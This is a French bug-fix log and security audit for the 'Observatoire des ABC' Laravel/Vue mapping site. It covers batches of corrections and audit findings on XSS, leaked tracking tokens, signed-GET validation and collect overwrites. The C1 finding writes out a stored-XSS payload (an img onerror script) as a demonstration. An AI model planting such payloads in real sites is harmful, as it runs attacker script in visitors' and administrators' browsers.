# FIXES.md — Audit des bugs potentiels de l'Observatoire des ABC

> ## Corrections appliquées (session du 2026-12-22)
>
> ### Lot 7 — « backend M31→M45 » : watchdog SSR, slugs, exports CSV, fraîcheur des sources, N+1 (M32→M45)
>
> - **M32** watchdog SSR fiabilisé : `SsrWatchdogCommand` ne fait rien si
>   `inertia.ssr.enabled` est faux ; `startProcess()` vérifie le port libre,
>   capture le code de sortie d'`exec()`, valide le PID (vivant) puis
>   interroge `/health` dans un délai borné (8 × 500 ms) — `SUCCESS` seulement
>   si le serveur répond, `FAILURE` + fin de log sinon. Scheduler :
>   `ssr:watchdog` n'est planifié que si le SSR est activé, avec
>   `withoutOverlapping()` + `onOneServer()`. Tests réécrits dont un test
>   de bout en bout réel (faux binaire node + serveur PHP santé) et un test
>   de planification conditionnée (env positionné avant le boot).
> - **M33** migration `2026_08_18_000001_ensure_projets_slug` réécrite :
>   backfill des slugs `NULL` **et** `''`, déduplication des doublons
>   (re-slug depuis le nom du projet), recréation de l'index unique s'il
>   manque (détecté via `Schema::getIndexes`), `down()` ne retire que ce que
>   la migration a ajouté. Calcul de slug LOCAL (ne consulte pas
>   `project_aliases`, absente sur les bases legacy à ce point de migration).
>   Tests : index recréé, 4 slugs distincts, idempotence, colonne absente.
> - **M34** `DataFixCommand::resoudreCommune()` ne tranche plus les homonymes
>   exacts par la population : un seul candidat géocodé → accepté, plusieurs →
>   `null` + ligne « Homonymes » → mise en vérification manuelle existante.
> - **M35** exports CSV assainis : nouveau `App\Support\CsvSecure` (cellules
>   commençant par `= + - @` préfixées d'une apostrophe — neutralisation des
>   formules tableur) + écriture via **league/csv** dans `ExportService` et
>   `VerifyCommand` (échappement RFC des `;`, guillemets, CRLF — l'ancien
>   `implode(';')` cassait la structure). Tests : round-trip league/csv
>   Reader, formules neutralisées, worklist `abc:verify` relue.
> - **M36** fraîcheur réelle des sources : `DataGouvResolver::resoudreAvecRevision()`
>   expose l'URL **et** la date `last_modified` de la révision retenue ;
>   nouvelle table `source_revisions` (migration
>   `2026_12_22_200000`, modèle `SourceRevision`, service
>   `SourceRevisionService`) alimentée par les collectors après ingestion
>   réussie (jamais sur repli pinné, jamais d'écrasement d'une date connue
>   par une date inconnue) ; `StatsService::meta()` fusionne date persistée
>   > date pinnée (structure de sortie inchangée, parité API). Correspondance
>   clé de résolution → clé affichée dans `config('abc.source_date_keys')`.
> - **M37a** sentinelles `(0,0)` exclues des calculs d'anomalies :
>   `AnomalyService::computeAnomalies()` et `distanceHorsPerimetre()` filtrent
>   `lon != 0 OR lat != 0` (comme `GeoJsonService`/`StatsService`) — le
>   centroïde médian n'est plus faussé et des communes saines ne sont plus
>   flaguées à ~2700 km. (M37b « réinitialisation globale » : lot 2.)
> - **M42** fin des N+1 d'écriture : nouveau `App\Support\MassUpdate`
>   (UPDATE groupé par paquets bornés) — branche **PostgreSQL** via
>   `jsonb_to_recordset` (PDO_pgsql envoyant tout en texte, un CASE ne peut
>   pas inférer les types : piège attrapé par un test réel sur le PostgreSQL
>   de dev, invisible sous SQLite), branche **SQLite** via CASE + IN
>   multi-colonnes. `GeocodeService::enrichGeocoding()` recharge `geo_cache`
>   en UNE requête et dénormalise en écritures groupées ;
>   `AnomalyService::computeAnomalies()` accumule puis écrit en paquets.
>   Tests : comptage de requêtes (≤ 4 UPDATE pour 250 lignes) + validation
>   manuelle PostgreSQL (booléens, floats, nulls, lignes non listées
>   préservées, rollback propre).
> - **M39** API V1 : UNE commune principale (première valide au sens
>   `lon != 0 OR lat != 0`, repli première) utilisée pour la géométrie
>   **et** les propriétés (`commune_principale`, `code_insee`,
>   `departement`, `region`) — fini les coordonnées d'une commune servies
>   avec le code INSEE d'une autre.
> - **M41** déduplication Fonds vert par identité exacte : worklist journalisée
>   indexée sur `année|ligne_id` (index chargé en une requête, décodage du
>   payload — fini le `LIKE '%ligne_id%'` qui laissait « 123 » masquer
>   « 9123 » et confondait les millésimes) ; `candidatsFondsVert()` compare
>   sur `(source, ligne_id)` — un rattachement 2024 ne masque plus une ligne
>   2025 au même n° de dossier.
> - **M43** patrimoine INPN : `PatrimoineFicheService::codesCommunesAbc()` et
>   le sitemap excluent les communes `anomalie=true` (et codes vides) de
>   l'éligibilité — un zonage ne touchant qu'une commune erronée n'obtient
>   plus de fiche publique ni d'URL sitemap.
> - **M44** `StatusRecomputeService` met `statut_maj_at = now()` lors d'un
>   changement de statut — le `<lastmod>` du sitemap ne reste plus figé à la
>   date héritée (2022) pour les projets dont le statut change.
> - **M45** `SlugHealthService::divergents()` dérive le slug calculé du
>   **nom affiché** (`nom_corrige ?? nom`) et non du nom source — la boucle
>   de réparation hérite du correctif.
>
> Vérifications lot 7 : **suite PHP complète 676 tests verts** (4759
> assertions, dont ~30 nouveaux tests M32→M45), Pint OK, PHPStan niveau 5
> scope CI complet OK, smoke test local 200 sur `/`, `/carte`, `/api/meta`,
> `/verify` (après `migrate` — la nouvelle table `source_revisions` est
> requise). Aucun fichier front touché : pas de build Vite ni de relance SSR.
>
> ### Lot 6 — « backend » : publication atomique, validations, caches, slugs (M19→M30 + M46)
>
> - **M19** publication atomique : `PropositionAbcController::store` et
>   `Api/ContributionController::store` enveloppent création de la contribution
>   + `applyContribution()` dans UNE `DB::transaction` ; un refus métier lève
>   la nouvelle exception `App\Exceptions\PublicationContributionRefusee`
>   (rollback complet → 422/redirection contrôlée), toute autre exception est
>   catchée (`report()` + réponse contrôlée). Fini les contributions
>   « en_attente » orphelines et les écritures partielles en cas d'exception.
> - **M21** validations par type sur le canal inscrit : `statut_suggere`
>   (statut), `annee_debut_suggeree` (date_debut), `lien`, `note`, `texte`
>   (autre) obligatoires + `annee_fin >= annee_debut` — miroir du canal
>   anonyme — PLUS gardes de défense en profondeur dans
>   `ContributionService::applyContributionVerrouillee` (contenu vide →
>   refus, années incohérentes → refus avant toute écriture).
> - **M22** `accepte_licence=false` refusé explicitement à la création
>   (règle `accepted`) ; les lectures publiques filtrent sur
>   `licence_acceptee IS NULL OR true` : `Api/ContributionController::index`
>   et `ContributionHistoriqueController::index`.
> - **M23** migration `2026_12_22_100000_elargir_colonnes_contenus_long` :
>   `projets.structure_porteuse` → varchar(300), `projets.url_page` →
>   varchar(500), `verifications.lien` → varchar(500),
>   `contributions.commentaire` → text (SQL brut par pilote, no-op SQLite).
>   Vérifiée sur le PostgreSQL de dev (information_schema) ; test fonctionnel
>   aux limites des validations.
> - **M24 (+M46)** `GeocodeService::communeDetail()` distingue désormais
>   `ok` / `inconnu` (vraie 404) / `indisponible` (429/5xx/réseau, avec
>   `timeout(10)` et capture de `ConnectionException` — corrige au passage
>   M46) au lieu d'un `null` ambigu. Les 4 appelants refusent les codes
>   inconnus et avortent sans écriture sur indisponibilité ;
>   `createCommunes()` reçoit des détails PRÉCHARGÉS (HTTP avant écritures)
>   et n'insère jamais une commune sur un null.
> - **M20** `User` ajouté aux modèles observés par `ApiCacheObserver` :
>   bascule d'anonymat ou suppression de compte incrémentent l'epoch du cache
>   API v1 (plus de nom périmé servi jusqu'au TTL — RGPD).
> - **M25** `ApiCache::representation()` (source unique de vérité partagée
>   avec `Api\V1\Controller::wantsGeoJson`) intégrée à `ApiCache::key()` +
>   `Vary: Accept` posé par `CacheApiResponse` (y compris sur les 304) : fini
>   le poisoning de variante via l'en-tête Accept. Vérifié en live (geo+json
>   puis json sur la même URL → Content-Type corrects).
> - **M26** ETag du GeoJSON étendu à `verifications` et `contributions`
>   (tables réellement sérialisées) : un changement de verdict seul ne
>   donne plus un 304 avec l'ancien statut.
> - **M27** sitemap indexé sur le MÊME epoch que les données :
>   `SitemapService::cleCourante()` = `abc:sitemap:v2:<epoch ApiCache>` ;
>   toute écriture invalide le cache API (observateurs — `Actualite` ajoutée
>   — + invalidations explicites du collect) périme automatiquement le
>   sitemap. `flush()` et `ActualiteController::forgetCachedPages()` oublient
>   la clé active + les clés héritées (avant : seule la clé légacy était
>   oubliée).
> - **M28** slugs d'actualités : `slugUnique()` avec suffixes -2, -3… en
>   excluant l'ID courant en update, et repli non vide (`actualite`) pour les
>   titres sans caractères slugifiables.
> - **M29** `Projet::makeUniqueSlug()` consulte aussi
>   `project_aliases.alias_slug` (en excluant les alias DU projet courant) :
>   plus de détournement d'URL par réattribution d'un slug aliasé.
> - **M30** `abc:import-sql` : liste blanche stricte des ordres de
>   transaction (seuls BEGIN/COMMIT/START TRANSACTION/END sous leur forme
>   exacte sont ignorés) ; tout autre ordre (ROLLBACK, COMMIT WORK…)
>   est REFUSÉ avant exécution ; le `catch` passe à `\Throwable` pour que le
>   message « rien n'a été écrit » soit toujours vrai.
>
> Vérifications lot 6 : **suite PHP complète 644 tests verts** (4625
> assertions, dont 26 nouveaux tests M19→M30), Pint OK, PHPStan niveau 5
> (scope CI complet) OK, migration M23 vérifiée sur le PostgreSQL de dev
> (types de colonnes relus dans information_schema), smoke test local 200 sur
> `/`, `/carte`, `/verify`, `/contributions`, `/actualites`, `/faq`,
> `/sitemap.xml`, `/api/abc.geojson`, négociation Accept v1 vérifiée en live.
>
> ### Lot 5 — « lot front » : hydratation SSR, robustesse Vue/Leaflet, dates (M6→M18)
>
> - **M6** hydratation SSR : `resources/js/app.js` utilise désormais
>   `createSSRApp` (comme `ssr.js`) au lieu de `createApp` — le HTML rendu par
>   le serveur est **hydraté** au lieu d'être détruit puis re-rendu. Sans SSR
>   (local), le conteneur `#app` vide bascule automatiquement sur un montage
>   client complet (vérifié dans le source Vue 3.5.43 : `hydrate()` fait
>   `patch(null, vnode, container)` si le conteneur est vide). Vérifié de bout
>   en bout avec le profil `ssr` : `/faq`, `/actualites`, `/carte`, `/verify`,
>   `/abc/{slug}` rendus côté serveur (DOM réel dans le HTML, 0
>   `[object Promise]`), shell client inchangé sur le port 8000 (SSR off).
> - **M7** branche mobile/desktop : `Projet.vue` initialise `isDesktop` à
>   `true` **des deux côtés** (SSR et premier rendu client) — plus de mismatch
>   d'hydratation sur mobile ; la valeur réelle `matchMedia` est appliquée au
>   montage puis suivie. Vérifié : le HTML SSR de `/abc/{slug}` contient la
>   branche desktop (`d-none d-lg-block` + `projet-map-card`).
> - **M9** mini-carte projet : `ProjetMap.vue` reconstruit la carte sur un
>   `watch` (id + statut + signature des communes géocodées `code:lat,lon`,
>   `flush: 'post'`) — après un reload Inertia (correction appliquée), à
>   l'apparition de la première commune géocodée ou à un changement de statut.
>   Auparavant, sans point géocodé au montage, la carte ne s'initialisait
>   **jamais**.
> - **M12** courses async après destruction : drapeau `destroyed` + compteur
>   `initSeq` (invalide les initialisations en vol) + `AbortController` sur
>   les requêtes axios (contours 60 s, GeoJSON) dans `ProjetMap.vue` et
>   `MapExplorer.vue` ; `clearTimeout` du debounce de recherche au démontage ;
>   gardes après chaque `await` (import Leaflet, loadData, suppression admin).
> - **M18** dates « jour seul » décalées d'un jour hors fuseaux positifs :
>   nouvel util `resources/js/utils/dates.js` (`parseDateProp` /
>   `formatDateProp`) qui ancre les `YYYY-MM-DD` à **midi local** (pattern de
>   `Pages/Map.vue`) et lit les date-heures `YYYY-MM-DD HH:MM:SS` en heure
>   locale. Appliqué à `MapExplorer.vue` (dates de sources), `Actualites.vue`,
>   `Actualite.vue` et `Admin/Actualites.vue`. 6 tests JS dédiés
>   (`tests/js/dates.test.mjs`, fuseaux Guadeloupe et UTC+14) — l'ancien code
>   affichait bien « 8 juillet » au lieu de « 9 juillet » en Guadeloupe.
> - **M13** FAQ : `history.replaceState(history.state, …)` au lieu de `null`
>   — l'état Inertia (page, scroll) n'est plus effacé, retour arrière réparé.
> - **M16** « Recentrer » exclut les ultramarins : `fitView()` cadre
>   désormais **tous** les points filtrés ; la vue Métropole déménage dans un
>   bouton dédié « Vue Métropole » de la barre latérale.
> - **M8** faux succès admin Actualités : `saveActualite` /
>   `destroyActualite` passent par les callbacks Inertia `onSuccess` /
>   `onError` / `onFinish` (router.post/put ne retournent pas la promesse
>   HTTP ; une 422 arrive par `onError`). Le succès ne s'affiche et le
>   formulaire ne se vide que sur succès réel.
> - **M10** double soumission des verdicts : garde `verdictSaving` + bouton
>   désactivé dans `Verify.vue` ; côté backend `VerificationController::store`
>   est enveloppé dans `DB::transaction()` avec `lockForUpdate()` sur le
>   projet et la vérification, et **détection de no-op** (verdict identique à
>   l'état courant → aucune écriture, aucun audit dupliqué) ; projet
>   inexistant → 404 au lieu d'une 500. 2 tests ajoutés.
> - **M11** formulaires de verdict figés : `Verify.vue` recrée le formulaire
>   depuis les props courantes à **chaque** ouverture du modal
>   (`nouveauForm()`), plus de valeurs d'avant reload qui écrasaient une
>   correction rechargée.
> - **M14** lien « Refuser » d'un mail hors première page :
>   `AdminPageController::contributions()` redirige vers la **page contenant
>   la proposition** visée (`pageDeContribution()`, même tri que la
>   pagination) ; à défaut, `Contributions.vue` affiche une erreur explicite
>   (« probablement déjà traitée ») au lieu d'un silence. 1 test ajouté
>   (25 propositions, cible en page 2).
> - **M15** debounces non annulés : `clearTimeout` au démontage +
>   numéro de séquence (seule la réponse de la recherche courante est
>   appliquée, y compris quand la saisie repasse sous 3 caractères) dans
>   `SuggestionModal.vue` et `ProposerAbc.vue` ; `clearTimeout` au démontage
>   dans `Admin/Comptes.vue`, `PatrimoineNaturaListe.vue`,
>   `PatrimoineZnieffListe.vue` (plus de `router.get()` différé qui ramène
>   l'utilisateur sur la page quittée).
> - **M17** assets perdus si un build échoue : `scripts/keep-previous-build.mjs`
>   gagne un mode `--build` (backup → build client → build SSR → **restore
>   garanti** même en cas d'échec, code de sortie = premier build en échec) ;
>   `package.json` `build` devient `node scripts/keep-previous-build.mjs
>   --build`. Testé en conditions réelles (build complet via Docker) et sur un
>   banc d'essai synthétique (vite qui vide outDir puis plante → exit 1 ET
>   anciens assets restaurés).
>
> Vérifications lot 5 : **suite PHP complète 618 tests verts** (4508
> assertions, dont 3 nouveaux tests M10/M14), **`npm run test:js` 112 tests
> verts** (dont 6 nouveaux M18), build Vite client + SSR OK (via le nouveau
> mode `--build`), Pint OK, PHPStan niveau 5 (scope CI complet) OK, rendu SSR
> de bout en bout vérifié (profil `ssr` + serveur PHP intégré : DOM réel,
> branche desktop de la carte projet, 0 `[object Promise]`), smoke test local
> 200 sur `/`, `/carte`, `/verify`, `/contributions`, `/actualites`, `/faq`.
>
> ### Lot 3 — « exploitation » : seed, cache sources, import legacy, backups (C9, C13, C8, C10, C11 + M47)
>
> - **C9** seed admin : `AdminUserSeeder` ne fait plus `updateOrCreate` — si le
>   compte `ADMIN_EMAIL` existe déjà, le seed n'y touche **plus du tout**
>   (mot de passe, nom, rôles inchangés) et l'avertit. Fini la
>   réinitialisation du mot de passe admin à chaque redémarrage du conteneur.
> - **C13** cache de téléchargement : `DownloadService` indexe désormais le
>   cache par **URL complète** (nom lisible + empreinte sha256 tronquée,
>   méthode publique `cachePath()`) et avec un **TTL** (`abc.cache_ttl_hours`,
>   défaut 24 h, env `SOURCES_CACHE_TTL_HOURS`, 0 = sans expiration). Une
>   nouvelle révision publiée sous une nouvelle URL (même nom de fichier) est
>   réellement retéléchargée ; deux sources homonymes ne se contaminent plus.
>   `DataFixCommand::lireRegistre()` (qui lisait le cache par nom en dur) et
>   les fixtures des tests de collecteurs ont été migrés sur `cachePath()`.
> - **C8** `abc:import-legacy` : refus explicite si une table cible contient
>   déjà des données (projets, communes, contributions, vérifications, audit,
>   geo_cache, **exclusions, alias, décisions de doublons**…) sauf `--force`
>   assumé ; tout l'import est enveloppé dans une `DB::transaction()` (une
>   erreur en cours de route ne laisse plus d'écritures partielles) ;
>   l'`entrypoint` Docker ne lance l'import que si projets **et** travail
>   humain sont à zéro, et son échec ne bloque plus le démarrage.
> - **C10** backups : la rotation est **sortie de `BackupService::backupDb()`**
>   et déclenchée par `abc:backup` **après** le succès de la copie distante —
>   un échec d'upload ne supprime plus rien. `upload()` distingue
>   `ok`/`skipped`/`failed` (fini le faux succès code 0 quand
>   `BACKUP_UPLOAD_CMD` est vide) ; en **production**, l'absence de
>   `BACKUP_UPLOAD_CMD` fait échouer la commande **avant** toute écriture.
>   Rotation **par format** (`.dump` / `.sql` / `.db`) : un dump SQL de
>   secours ne fait plus tourner les vrais dumps `pg_dump`.
> - **C11** export deploy / fallback backup : `SqlDumpService` émet des
>   `SELECT setval(pg_get_serial_sequence(...), COALESCE(MAX(id),1), ...)`
>   pour chaque colonne auto-incrémentée détectée via `information_schema`
>   (uniquement sous PostgreSQL) — après restauration, la prochaine insertion
>   ne viole plus la contrainte d'unicité. Vérifié sur le PostgreSQL réel
>   (9 séquences détectées, EXPLAIN valide, export réel inspecté).
> - **M47** (bonus, même fichier) : la table `doublon_decisions` rejoint les
>   tables dumpées par `abc:export-deploy` et le fallback de backup.
> - **Hotfix CI** : `BackupController` (POST /api/admin/backup, page admin
>   Maintenance) utilisait l'ancien contrat de `backupDb()` (`kept` supprimé).
>   L'orchestration complète est extraite dans `BackupService::runFullBackup()`
>   (garde-fou prod + dump + upload + rotation), partagée par `abc:backup` et
>   le contrôleur — un clic admin ne contourne plus la politique. Contrat JSON
>   conservé (`path`, `kept`, `format`, + `upload`) : aucun changement front.
>   3 tests ajoutés ; PHPStan joué sur le périmètre CI complet (app/config/routes).
>
> ### Lot 3.1 — politique backup sans cible externe + visibilité scheduler (BACKUP_REQUIRE_OFFSITE, M31)
>
> - **BACKUP_REQUIRE_OFFSITE** (env, défaut **false**) : le garde-fou C10 ne
>   bloque la production que si cette variable est `true`. Sans cible externe
>   disponible, la sauvegarde **locale** tourne avec un avertissement affiché
>   **et journalisé** (`Log::warning` dans `runFullBackup`) — mieux que zéro
>   sauvegarde du tout (elle protège des suppressions accidentelles et erreurs
>   de déploiement, pas de la perte du disque). À passer à `true` le jour où
>   `BACKUP_UPLOAD_CMD` est configuré.
> - **M31** : les tâches planifiées en arrière-plan (`abc:backup`,
>   `abc:purger-ip-hash`, `abc:rappel-contributions-attente`, `abc:collect`)
>   journalisent leur sortie dans `storage/logs/scheduler.log` (au lieu de
>   `/dev/null`) et déclenchent une alerte `Log::error` via `onFailure` sur
>   code de sortie non nul — `onFailure` fonctionne bien pour
>   `runInBackground` (c'est `schedule:finish` qui transmet le code réel).
>   `ssr:watchdog` (toutes les minutes) n'est volontairement pas journalisé.
>
> Vérifications lot 3.1 : **suite complète 602 tests / 4382 assertions verts**,
> PHPStan périmètre CI complet OK, Pint OK, `abc:backup` réel exécuté
> (avertissement visible dans la sortie ET dans `storage/logs/laravel.log`),
> nouveau `SchedulerVisibilityTest`.
>
> ### Lot 4 — données & anti-spam (C12, C16, C17, M1, M2, M3, M4)
>
> - **C12** géocodage : la sentinelle lon=0/lat=0 n'est écrite que sur une
>   VRAIE 404 (code inconnu de l'API). Les erreurs transitoires (429, 5xx,
>   réseau) n'écrivent plus rien : le code est retenté au prochain passage
>   au lieu d'être blacklisté durablement. Compteurs ok/inconnus/echecs
>   remontés ; `abc:geocode` retourne FAILURE si des erreurs transitoires
>   ont eu lieu (simple avertissement dans `abc:collect`) ; le compteur
>   « fetched » des contours compte les contours réellement obtenus (plus
>   les codes tentés).
> - **C16** parseur CSV de repli réécrit en une passe sur le texte : un
>   guillemet n'ouvre un champ quoté qu'EN DÉBUT DE CHAMP (l'apostrophe de
>   « L'Arbre » n'ouvre plus rien), les champs quotés multi-lignes sont
>   assemblés, et au-delà de 50 % de lignes ignorées (TAUX_IGNORE_MAX) le
>   fichier est REFUSÉ (RuntimeException) plutôt que d'ingérer
>   silencieusement un fichier à moitié vide — qui aurait provoqué des
>   suppressions « stale » en cascade au collect.
> - **C17** import INPN : garde-fou d'environnement (refusé hors
>   local/development/testing sans `--force`), prévalidation de TOUS les
>   fichiers requis avant toute écriture (`fichiersManquants`), chaque
>   source importée dans UNE transaction (erreur en cours de route =
>   rollback complet, tables préservées), et version enregistrée APRÈS la
>   jointure spatiale pour les aires.
> - **M1** anti-spam : fini le captcha « somme de deux chiffres » dont les
>   opérandes fuyaient dans le JSON (résolvable par un robot en parsant
>   deux entiers — le HMAC n'empêchait que la falsification). Nouveau
>   défi : question dont la réponse n'est pas déductible de la réponse
>   HTTP, stockée côté serveur sous un jeton aléatoire à USAGE UNIQUE,
>   borné dans le temps, réponse normalisée (casse/accents/espaces). Le
>   plafond IP, le honeypot et le temps de remplissage minimal restent les
>   barrières principales (documenté comme tel).
> - **M2** erreur SMTP après commit : notification des modérateurs en
>   try/catch par destinataire (service) + filet dans le contrôleur — le
>   visiteur reçoit quand même son 201 avec référence et lien de suivi au
>   lieu d'une 500 qui l'incitait à réessayer (doublons). Erreurs
>   journalisées (Log::error).
> - **M3** notes internes hors props publiques : `note_admin` n'est plus
>   envoyée dans l'historique public (visible uniquement dans le panneau
>   admin) ; `note_auto` est retirée des props de /verify pour tout
>   visiteur sans rôle admin/modérateur. **Arbitrage utilisateur** : la
>   note libre du modérateur reste **visible sur la page de suivi à
>   jeton** (le porteur du jeton = l'auteur de la proposition voit la note
>   sur SA proposition ; la liste publique, elle, ne l'expose pas).
> - **M4** Matomo en singleton : chargement déplacé dans
>   `utils/consent.js` (`loadMatomoOnce`, drapeau au niveau module + garde
>   DOM `script[data-abc-matomo]`) — un remontage de ConsentBanner en
>   navigation SPA ne réinsère plus matomo.js et ne compte plus de
>   pageview en double ; `app.js` reste le seul responsable des pageviews
>   de navigation.
>
> Vérifications lot 4 : **suite PHP complète 615 tests / 4488 assertions
> verts**, **106 tests JS verts** (dont 3 nouveaux `matomo.test.mjs`),
> build Vite client + SSR OK, Pint OK (17 fichiers), PHPStan périmètre CI
> complet OK, smoke test local 200 sur /, /carte, /verify, /contributions,
> /confidentialite.
>
> Vérifications lot 3 : **suite PHP complète 597 tests verts** (4364
> assertions, dont 22 nouveaux tests C8/C9/C10/C11/C13/M47), Pint OK
> (18 fichiers), PHPStan niveau 5 OK (périmètre `app`/`config`), smoke test
> local 200 sur `/`, `/carte`, `/verify`, `/contributions`, `/login`,
> `/api/meta`, `abc:backup` et `abc:export-deploy` exécutés réels en dev.
>
> ### Lot 2 — « le travail humain n'est jamais perdu » (C4, C5, C6, C7, C14, C15, M38, M40)
>
> - **C4** collect et communes : `ProjetRepository::upsertProjet()` ne fait plus
>   delete + insert ; nouvelle méthode `syncCommunes()` qui préserve les communes
>   ajoutées par une contribution `commune_ajout` validée (même absentes de la
>   source) et ne réinsère pas celles retirées par une `commune_retrait` validée
>   (même présentes dans la source). Upsert sur la clé primaire composite :
>   les coordonnées géocodées ne sont plus effacées à chaque collect. Le retrait
>   de la contribution lève la protection (la source reprend la main).
> - **C5** `retirerNouveauProjet()` détache TOUTES les contributions du projet
>   avant suppression (pattern d'`applySignalementInexistant`) et refuse le
>   retrait si le projet a été fusionné (alias).
> - **C6** retraits en LIFO : `retraitBloqueParContributionPosterieure()` refuse
>   de retirer une contribution tant qu'une plus récente portant le même état
>   est publiée (sinon le snapshot restauré écraserait l'effet de la récente).
>   Sans snapshot « avant », le retrait est refusé si une autre contribution
>   validée porte l'état.
> - **C7** transactions + `lockForUpdate()` + re-contrôle du statut dans
>   `applyContribution`, `revertContribution`, `modifierContribution` et
>   `ContributionAnonymeService::refuser()` (qui échoue explicitement si la
>   proposition a été traitée entre-temps).
> - **C14** `applyNouveauProjet()` refuse de recréer un ID exclu
>   (`project_exclusions`) ou fusionné (`project_aliases`).
> - **C15** `deleteStaleProjects()` : les protections (NOT EXISTS vérifications /
>   contributions / financements) sont portées par le DELETE lui-même — une
>   écriture humaine concurrente est respectée dans le même ordre SQL.
> - **M38** `projectStateOf()` préserve les années nulles (plus de cast à 0) ;
>   le retrait ne restaure les dates que pour les contributions `date_debut`.
> - **M40** fusion : lien de vérification du doublon préservé (adopté ou gardé
>   dans la note), `documents_json` fusionnés (union dédoublonnée), financements
>   dédoublonnés sur `(source, ligne_id)` au lieu d'un update en masse qui
>   violait la contrainte unique.
> - **Bonus trouvé en testant** : le modèle `Enrichissement` n'avait pas de
>   `$primaryKey` (la table a `projet_id` comme PK) → ses `update()`/`delete()`
>   ciblaient `where id is null` et ne modifiaient **silencieusement aucune
>   ligne** — la concaténation de description à la fusion était déjà cassée
>   avant ce lot. Corrigé + annotation `@property`.
> - **Bonus** : réinitialisation globale des flags d'anomalie au début de
>   `computeAnomalies()` (rendu nécessaire par l'upsert des communes, corrige
>   au passage le point M37 « anomalie jamais réinitialisée »).
>
> Vérifications lot 2 : **suite PHP complète 575 tests verts** (4301 assertions,
> dont 13 nouveaux tests C4/C5/C6/C7/C14/M38/M40), Pint OK, PHPStan niveau 5 OK.
>
> ### Lot 1 — sécurité immédiate (C1, C2, C3, M5, B4)
>
> - **C1** XSS popups : `esc()` partagé dans `map/constants.js`, appliqué à toutes
>   les valeurs de `popupBuilders.js`, tooltips de `MapExplorer.vue`/`ProjetMap.vue`,
>   `srcChip`/`delBtn` ; ~20 tests JS ajoutés (103 tests JS au total, tous verts).
> - **C2** fuite jeton Matomo : `isSensitivePath()` dans `utils/consent.js`
>   (suivi, liens signés, reset password, verify-email), appliqué dans
>   `ConsentBanner.vue` (chargement) et `app.js` (navigations SPA) + tests.
> - **C3** GET signé : `MailContributionController::confirmer()` (page de
>   confirmation Blade autonome + redirection login pour les invités +
>   vérification `Auth::id() === pour` et rôle) et `valider()` en POST
>   (`auth`+`verified`+rôle+CSRF) ; texte du mail mis à jour ; tests réécrits.
> - **M5** URL `javascript:` : `ContributionService::urlHttpValide()` appliqué
>   aux 4 contrôleurs (contributions inscrites/anonymes, verdicts, proposition
>   ABC) + gardes `^https?://` côté client (Projet, Verify, Admin
>   Contributions/Journaux, contributionDisplay, popupBuilders `safeHttpUrl`)
>   + 4 tests PHP.
> - **B4** `/api/diag` : route supprimée, `DiagController` supprimé (aucun
>   utilisateur identifié).
>
> Vérifications : 152 tests PHP ciblés verts, Pint OK (13 fichiers), PHPStan
> niveau 5 OK, build Vite client + SSR OK, smoke test local 200 sur
> `/`, `/contributions`, `/login`, `/carte`.

> Revue statique du code (lecture seule, aucun fichier modifié, aucun test exécuté).
> Méthode : 4 audits parallèles (services/collectors, contrôleurs/routes/modèles,
> commandes/config/migrations, front Vue/JS) + vérification manuelle des points
> les plus critiques. Les points marqués **[vérifié]** ont été relus et confirmés
> dans le code par l'auditeur principal.
>
> Sévérités :
> - **Critique** : sécurité (XSS, fuite de données), perte de travail humain,
>   violation des invariants métier, sauvegarde/restauration compromise.
> - **Moyenne** : bug fonctionnel visible, course, cache périmé, erreur 500 évitable.
> - **Basse** : gêne mineur, robustesse, hygiène.

---

## Critiques

### C1. XSS stockée dans les popups Leaflet via `structure_porteuse` **[vérifié]**
- **Fichiers** : `resources/js/map/popupBuilders.js:86-87` (aussi 194, 242, 341), injecté par `resources/js/Components/MapExplorer.vue:86-87` ; source : `app/Http/Controllers/Api/ContributionController.php` (validation `structure_porteuse` = simple `string|max:300`), `app/Services/ContributionService.php:714-726` (`applyStructurePorteuse`), `app/Services/GeoJsonService.php:60`.
- **Constat** : `structure_porteuse`, `commune`, `departement` sont concaténés dans du HTML sans échappement (`Structure : ${p.structure_porteuse || '—'}`), puis Leaflet l'affecte via `innerHTML`. Or un compte vérifié (inscription ouverte) publie ses corrections **immédiatement** (modération a posteriori).
- **Scénario** : un membre vérifié envoie `structure_porteuse=<img src=x onerror=alert(document.domain)>` avec une source quelconque. La correction est appliquée, le GeoJSON la transporte, et le JS s'exécute chez **tout visiteur** ouvrant le popup — y compris un admin.
- **Correction** : échapper toutes les valeurs dynamiques avec `esc()` dans `popupBuilders.js` et les tooltips de `MapExplorer.vue` (ou construire le popup en DOM avec `textContent`) ; assainir aussi côté service ; ajouter un test de bout en bout POST → GeoJSON → `buildPopup()` avec du HTML en entrée.

### C2. Jeton de suivi de contribution anonyme fuité vers Matomo
- **Fichiers** : `resources/js/Pages/ContributionSuivi.vue:10,22`, `resources/js/Components/Layout.vue:85`, `resources/js/Components/ConsentBanner.vue:46,57-58`, `resources/js/app.js:15-17`.
- **Constat** : la page de suivi affiche « aucun cookie ni traceur » mais utilise `Layout`, qui monte `ConsentBanner` et charge Matomo **par défaut**. Le jeton est dans le **chemin** `/contributions/suivi/{token}` (48 caractères) : il est tracké même si les paramètres de requête étaient anonymisés, et le handler SPA envoie explicitement l'URL complète via `setCustomUrl`.
- **Scénario** : un anonyme ouvre son lien de suivi ; `trackPageView` enregistre l'URL avec le jeton dans Matomo. Quiconque accède aux logs analytics peut réutiliser le jeton pour lire la proposition, son contenu et son commentaire.
- **Correction** : exclure les pages à jeton et les URL signées du tracking (layout sans `ConsentBanner`, ou liste d'exclusion dans le handler `navigate`) ; ne jamais passer ces chemins à `setCustomUrl`.

### C3. Validation de contribution par GET signé, sans authentification du cliqueur **[vérifié]**
- **Fichiers** : `routes/web.php:123-126`, `app/Http/Controllers/Admin/MailContributionController.php:23-37,59-64`, `app/Mail/ContributionAnonymeRecue.php:67-74,95-96`.
- **Constat** : les boutons « Valider / Refuser » des emails sont des GET signés hors groupe `auth`. Le contrôleur vérifie que le compte nommé `pour` dans l'URL a encore un rôle de modération — **pas l'identité de la personne qui clique**. Un GET modifie l'état (publication immédiate de la correction).
- **Scénario** : (a) un scanner antivirus ou le préchargement d'un client mail suit le lien et publie la contribution sans action humaine ; (b) un email transféré permet à un tiers de valider, l'action étant créditée au modérateur destinataire.
- **Correction** : faire aboutir le GET sur une page de confirmation, puis exiger un POST avec `auth`, `verified`, rôle et `Auth::id() === $pour` + CSRF ; transition atomique `en_attente → traitée`.

### C4. Le collect écrase les modifications humaines du périmètre (communes)
- **Fichiers** : `app/Services/ProjetRepository.php:146-170`.
- **Constat** : chaque upsert du collect **supprime toutes les communes** du projet puis réinsère celles de la source. Viole l'invariant n°1 d'AGENTS.md (« le collect ne touche jamais le travail humain »).
